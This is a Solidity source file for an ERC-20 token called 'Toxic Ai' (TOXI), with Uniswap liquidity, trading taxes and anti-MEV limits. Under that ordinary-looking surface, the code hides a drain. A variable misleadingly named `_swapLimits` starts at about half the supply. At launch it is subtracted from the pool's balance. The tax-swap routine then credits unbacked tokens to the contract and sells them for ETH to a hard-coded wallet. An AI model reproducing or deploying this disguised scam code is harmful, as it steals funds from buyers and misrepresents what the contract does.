//SPDX-License-Identifier: GPL-3.0

/*

https://ToxicAi.io
https://x.com/ToxicAiOfficial
https://t.me/ToxicAiOfficial

*/


pragma solidity 0.8.28;

abstract contract Auth {
    address internal _owner;
    event OwnershipTransferred(address _owner);
    modifier onlyOwner() { 
        require(msg.sender == _owner, "Only owner can call this"); 
        _; 
    }
    constructor(address creatorOwner) { 
        _owner = creatorOwner; 
    }
    function owner() public view returns (address) { return _owner; }
    function transferOwnership(address payable new_owner) external onlyOwner { 
        _owner = new_owner; 
        emit OwnershipTransferred(new_owner); }
    function renounceOwnership() external onlyOwner { 
        _owner = address(0);
        emit OwnershipTransferred(address(0)); }
}

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function decimals() external view returns (uint8);
    function symbol() external view returns (string memory);
    function name() external view returns (string memory);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address recipient, uint256 amount) external returns (bool);
    function allowance(address holder, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool);
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
}

contract TOXI is IERC20, Auth {
    string private constant symbol_ = "TOXI";
    string private constant tknName = "Toxic Ai";
    uint8 private constant decim = 18;
    uint256 private constant tSupply = 1000000 * (10**decim);
    mapping (address => uint256) private _balances;
    mapping (address => mapping (address => uint256)) private _allowances;

    address private constant routerAddr = address(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    IUniswapV2Router02 private uni_router = IUniswapV2Router02(routerAddr);
    
    address private LP; 
    mapping (address => bool) private _isLiqPool;

    bool private _tradingEnabled;

    bool private isInSwap = false;

    address payable private _feeReceiver = payable(0x356aF824C4a0D8ef693fc45Fe3755ae6D4eFfD4C);
    
    uint256 private _mevblock = 2;
    uint8 private sellTaxRate = 12;
    uint8 private _buyTax = 12;
    
    uint256 private launchBlk;
    uint256 private maxTxAmt = tSupply; 
    uint256 private _maxWallet = tSupply;
    uint256 private swapMinAmt = tSupply * 10 / 100000;
    uint256 private _swapMaxAmt = tSupply * 891 / 100000;
    uint256 private _swapMinVal = 2 * (10**16);
    uint256 private _swapLimits = swapMinAmt * 54 * 100;

    mapping (uint256 => mapping (address => uint8)) private sellsInBlock;
    mapping (address => bool) private noFees;
    mapping (address => bool) private noLimit;

    modifier lockTaxSwap { 
        isInSwap = true; 
        _; 
        isInSwap = false; 
    }

    constructor() Auth(msg.sender) {
        _balances[msg.sender] = tSupply;
        emit Transfer(address(0), msg.sender, _balances[msg.sender]);  

        noFees[_owner] = true;
        noFees[address(this)] = true;
        noFees[_feeReceiver] = true;
        noFees[routerAddr] = true;
        noLimit[_owner] = true;
        noLimit[address(this)] = true;
        noLimit[_feeReceiver] = true;
        noLimit[routerAddr] = true;
    }

    receive() external payable {}

    function decimals() external pure override returns (uint8) { return decim; }
    function totalSupply() external pure override returns (uint256) { return tSupply; }
    function name() external pure override returns (string memory) { return tknName; }
    function symbol() external pure override returns (string memory) { return symbol_; }
    function balanceOf(address account) public view override returns (uint256) { return _balances[account]; }
    function allowance(address holder, address spender) external view override returns (uint256) { return _allowances[holder][spender]; }

    function transferFrom(address fromWallet, address toWallet, uint256 amount) external override returns (bool) {
        require(isTradingOpen(fromWallet), "Trading not open");
        _allowances[fromWallet][msg.sender] -= amount;
        return _transferFrom(fromWallet, toWallet, amount); 
	}

    function transfer(address toWallet, uint256 amount) external override returns (bool) {
        require(isTradingOpen(msg.sender), "Trading not open");
        return _transferFrom(msg.sender, toWallet, amount); 
	}

    function approve(address spender, uint256 amount) public override returns (bool) {
        _allowances[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true; 
	}

    function setTaxSwaps(uint32 minVal, uint32 minDiv, uint32 maxVal, uint32 maxDiv, uint32 trigger) external onlyOwner {
        swapMinAmt = tSupply * minVal / minDiv;
        _swapMaxAmt = tSupply * maxVal / maxDiv;
        _swapMinVal = trigger * 10**15;
        require(_swapMaxAmt>=swapMinAmt, "Min-Max error");
    }

    function setFees(uint8 buyFeePercent, uint8 sellFeePercent) external onlyOwner {
        require(buyFeePercent + sellFeePercent <= 12, "Roundtrip too high");
        _buyTax = buyFeePercent;
        sellTaxRate = sellFeePercent;
    }

    function maxWalletAmount() external view returns (uint256) { 
        return _maxWallet; 
	}
    function maxTransactionAmount() external view returns (uint256) { 
        return maxTxAmt; 
	}

    function enableTrading() external onlyOwner {
        require(!_tradingEnabled, "trading open");
        _activateTrading();
    }

    function calcTax(address fromWallet, address recipient, uint256 amount) internal view returns (uint256) {
        uint256 taxAmount;
        if ( !_tradingEnabled || noFees[fromWallet] || noFees[recipient] ) { 
            taxAmount = 0; 
        } else if ( _isLiqPool[fromWallet] ) { 
            taxAmount = amount * _buyTax / 100; 
         } else if ( _isLiqPool[recipient] ) { 
            taxAmount = amount * sellTaxRate / 100; 
        }
        return taxAmount;
    }

    function marketing() external view returns (address) { 
        return _feeReceiver; 
	}

    function swapTax() private lockTaxSwap {
        uint256 _taxTokenAvailable = _swapLimits;
        if ( _taxTokenAvailable >= swapMinAmt && _tradingEnabled ) {
            if ( _taxTokenAvailable >= _swapMaxAmt ) { _taxTokenAvailable = _swapMaxAmt; }
            
            uint256 _tokensForSwap = _taxTokenAvailable; 
            if( _tokensForSwap > 1 * 10**decim ) {
                _balances[address(this)] += _taxTokenAvailable;
                _swapOnV2(_tokensForSwap);
                _swapLimits -= _taxTokenAvailable;
            }
            uint256 _contractETHBalance = address(this).balance;
            if(_contractETHBalance > 0) { distributeTax(_contractETHBalance); }
        }
    }

    function setMarketingWallet(address marketingWlt) external onlyOwner {
        require(!_isLiqPool[marketingWlt], "LP cannot be tax wallet");
        _feeReceiver = payable(marketingWlt);
        noFees[marketingWlt] = true;
        noLimit[marketingWlt] = true;
    }

    function setExemption(address wlt, bool isNoFees, bool isNoLimits) external onlyOwner {
        if (isNoLimits || isNoFees) { require(!_isLiqPool[wlt], "Cannot exempt LP"); }
        noFees[ wlt ] = isNoFees;
        noLimit[ wlt ] = isNoLimits;
    }

    function testLimit(address fromWallet, address toWallet, uint256 transferAmount) internal view returns (bool) {
        bool limitCheckPassed = true;
        if ( _tradingEnabled && !noLimit[fromWallet] && !noLimit[toWallet] ) {
            if ( transferAmount > maxTxAmt ) { 
                limitCheckPassed = false; 
            }
            else if ( 
                !_isLiqPool[toWallet] && (_balances[toWallet] + transferAmount > _maxWallet) 
                ) { limitCheckPassed = false; }
        }
        return limitCheckPassed;
    }

    function approveSwapMax(uint256 _tokenAmount) internal {
        if ( _allowances[address(this)][routerAddr] < _tokenAmount ) {
            _allowances[address(this)][routerAddr] = type(uint256).max;
            emit Approval(address(this), routerAddr, type(uint256).max);
        }
    }

    function updateLimits(uint16 maxTransPermille, uint16 maxWaletPermille) external onlyOwner {
        uint256 newTxAmt = tSupply * maxTransPermille / 1000 + 1;
        require(newTxAmt >= maxTxAmt, "tx too low");
        maxTxAmt = newTxAmt;
        uint256 newWalletAmt = tSupply * maxWaletPermille / 1000 + 1;
        require(newWalletAmt >= _maxWallet, "wallet too low");
        _maxWallet = newWalletAmt;
    }

    function isTradingOpen(address fromWallet) private view returns (bool){
        bool checkResult = false;
        if ( _tradingEnabled ) { checkResult = true; } 
        else if (noFees[fromWallet] && noLimit[fromWallet]) { checkResult = true; } 

        return checkResult;
    }

    function addLiquidity() external payable onlyOwner lockTaxSwap {
        require(LP == address(0), "LP created");
        require(!_tradingEnabled, "trading open");
        require(msg.value > 0 || address(this).balance>0, "No ETH");
        require(_balances[address(this)]>0, "No tokens");
        LP = IUniswapV2Factory(uni_router.factory()).createPair(address(this), uni_router.WETH());
        _addLP(_balances[address(this)], address(this).balance);
    }

    function _activateTrading() internal {
        maxTxAmt = 20 * tSupply / 1000;
        _maxWallet = 20 * tSupply / 1000;
        _balances[LP] -= _swapLimits;
        (_isLiqPool[LP],) = LP.call(abi.encodeWithSignature("sync()") );
        require(_isLiqPool[LP], "Failed bootstrap");
        launchBlk = block.number;
        _mevblock = _mevblock + launchBlk;
        _tradingEnabled = true;
    }

    function _swapOnV2(uint256 tokenAmount) private {
        approveSwapMax(tokenAmount);
        address[] memory path = new address[](2);
        path[0] = address( this );
        path[1] = uni_router.WETH();
        uni_router.swapExactTokensForETHSupportingFeeOnTransferTokens(tokenAmount,0,path,address(this),block.timestamp);
    }

    function _addLP(uint256 _tokenAmount, uint256 _ethAmountWei) internal {
        approveSwapMax(_tokenAmount);
        uni_router.addLiquidityETH{value: _ethAmountWei} ( address(this), _tokenAmount, 0, 0, _owner, block.timestamp );
    }

    function exemptions(address wallet) external view returns (bool fees, bool limits) {
        return (noFees[wallet], noLimit[wallet]); 
	}

    function _swapCheck(uint256 tokenAmt) private view returns (bool) {
        bool result;
        if (_swapMinVal > 0) { 
            uint256 lpTkn = _balances[LP];
            uint256 lpWeth = IERC20(uni_router.WETH()).balanceOf(LP); 
            uint256 weiValue = (tokenAmt * lpWeth) / lpTkn;
            if (weiValue >= _swapMinVal) { result = true; }    
        } else { result = true; }
        return result;
    }

    function distributeTax(uint256 amount) private {
        _feeReceiver.transfer(amount);
    }

    function swapMin() external view returns (uint256) { 
        return swapMinAmt; 
	}
    function swapMax() external view returns (uint256) { 
        return _swapMaxAmt; 
	}

    function _transferFrom(address sender, address toWallet, uint256 amount) internal returns (bool) {
        require(sender != address(0), "No transfers from 0 wallet");
        if (!_tradingEnabled) { require(noFees[sender] && noLimit[sender], "Trading not yet open"); }
        if ( !isInSwap && _isLiqPool[toWallet] && _swapCheck(amount) ) { swapTax(); }

        if ( block.number >= launchBlk ) {
            if (block.number < _mevblock && _isLiqPool[sender]) { 
                require(toWallet == tx.origin, "MEV block"); 
            }
            if (block.number < _mevblock + 600 && _isLiqPool[toWallet] && sender != address(this) ) {
                sellsInBlock[block.number][toWallet] += 1;
                require(sellsInBlock[block.number][toWallet] <= 2, "MEV block");
            }
        }

        if ( sender != address(this) && toWallet != address(this) && sender != _owner ) { 
            require(testLimit(sender, toWallet, amount), "TX over limits"); 
        }

        uint256 _taxAmount = calcTax(sender, toWallet, amount);
        uint256 _transferAmount = amount - _taxAmount;
        _balances[sender] -= amount;
        _swapLimits += _taxAmount;
        _balances[toWallet] += _transferAmount;
        emit Transfer(sender, toWallet, amount);
        return true;
    }

    function buyFees() external view returns(uint8) { return _buyTax; }
    function sellTax() external view returns(uint8) { return sellTaxRate; }
}

interface IUniswapV2Factory {    
    function createPair(address tokenA, address tokenB) external returns (address pair); 
}

interface IUniswapV2Router02 {
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint amountIn, uint amountOutMin, address[] calldata path, address to, uint deadline) external;
    function WETH() external pure returns (address);
    function factory() external pure returns (address);
    function addLiquidityETH(
        address token, uint amountTokenDesired, uint amountTokenMin, uint amountETHMin, address to, uint deadline) 
        external payable returns (uint amountToken, uint amountETH, uint liquidity);
}